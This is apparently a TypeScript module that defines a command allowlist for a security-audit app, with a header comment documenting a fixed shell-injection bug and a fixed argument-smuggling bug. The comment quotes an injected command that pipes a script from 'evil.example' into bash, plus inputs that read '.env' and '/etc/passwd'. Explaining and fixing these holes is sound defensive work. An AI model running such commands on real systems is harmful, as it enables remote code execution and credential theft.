/**
 * ===========================================================================
 *  3.6  COMMAND ALLOWLIST - the most dangerous surface in the app
 * ===========================================================================
 *
 *  THE BUG THAT WAS HERE (BLOCK severity - full remote code execution)
 *    The original guard checked that a command STARTED WITH something on the
 *    allowlist, then passed the whole string to exec(), which runs it through
 *    a shell. This passes the check:
 *
 *        ls -la; curl https://evil.example/x.sh | bash
 *
 *    The shell treats ";" as "and then run this too". The allowlist inspected
 *    the beginning; the shell executed all of it - on a machine holding the
 *    Supabase service-role key and the AI provider key.
 *
 *  THE FIX IS TWO INDEPENDENT HALVES
 *    1. Reject shell metacharacters BEFORE the allowlist runs (below).
 *    2. Run via execFile with an ARGUMENT ARRAY and no shell (7.3), so there
 *       is no shell to inject into even if this list grows carelessly.
 *
 *    Either half alone would stop the attack above. Both are kept because
 *    defence that depends on one check being perfect is not defence.
 *
 *  THE GENERAL RULE
 *    exec() builds a string and hands it to a shell. execFile() hands a
 *    program a list of arguments. Wherever you can choose the second, do -
 *    it is the same principle as parameterised SQL.
 *
 *  ===========================================================================
 *  THE SECOND BUG, FOUND WHEN THIS SURFACE WAS ABOUT TO BE WIDENED
 *  ===========================================================================
 *    The fix above closed shell injection and left argument smuggling wide
 *    open. The check was `t === a || t.startsWith(a + " ")`, so every entry
 *    permitted arbitrary EXTRA arguments:
 *
 *        cat package.json ../../.env      allowed
 *        cat package.json /etc/passwd     allowed
 *        ls -la /root                     allowed
 *        npm audit --registry http://...  allowed
 *
 *    No shell is involved, so the metacharacter check never fires and
 *    execFile happily passes the extra arguments to a program delighted to
 *    accept them. `cat` with a second filename is an arbitrary file read of
 *    the machine holding QWEN_API_KEY and DATABASE_URL.
 *
 *    It had not bitten anybody because CLI_EXECUTION_ENABLED is off by
 *    default and the route is operator-only. It was found while turning that
 *    flag ON, which is the moment a dormant hole stops being dormant.
 *
 *    THE FIX IS EXACT MATCHING. Every entry below is a complete command, so
 *    there is nothing for an extra argument to attach to. A command that
 *    genuinely needs a variable part does not belong here at all - see 3.14,
 *    where the server owns the whole argument vector and the caller picks
 *    from a fixed set of profiles.
 *
 *  EDIT THIS FILE WHEN
 *    - you want to permit another fixed command (add it in full, exactly)
 */

export const ALLOWED_COMMANDS: readonly string[] = [
  "npm audit",
  "npm audit --json",
  "npm outdated",
  "npx snyk test",
  "pip-audit",
  "pip-audit --json",
  "bandit -r .",
  "semgrep --config auto .",
  "trivy fs .",
  "git log --oneline -20",
  "git diff HEAD",
  "cat package.json",
  "cat requirements.txt",
  "cat pyproject.toml",
  "cat Pipfile",
  "cat Gemfile",
  "cat go.sum",
  "cat go.mod",
  "ls -la",
  "ls",
];

/** Anything that could change how a shell parses the string. */
const SHELL_METACHARS = /[;&|`$(){}<>\\!#\n\r'"]/;

export function isCommandAllowed(command: string): boolean {
  // Collapse internal whitespace so "npm  audit" is the same command as
  // "npm audit", rather than a way to miss the comparison.
  const t = command.trim().replace(/\s+/g, " ");
  if (SHELL_METACHARS.test(t)) return false;

  // EXACT. Not startsWith. See the note above on what the prefix form
  // permitted, and 3.14 for how a command with a variable part is handled
  // instead.
  return ALLOWED_COMMANDS.includes(t);
}
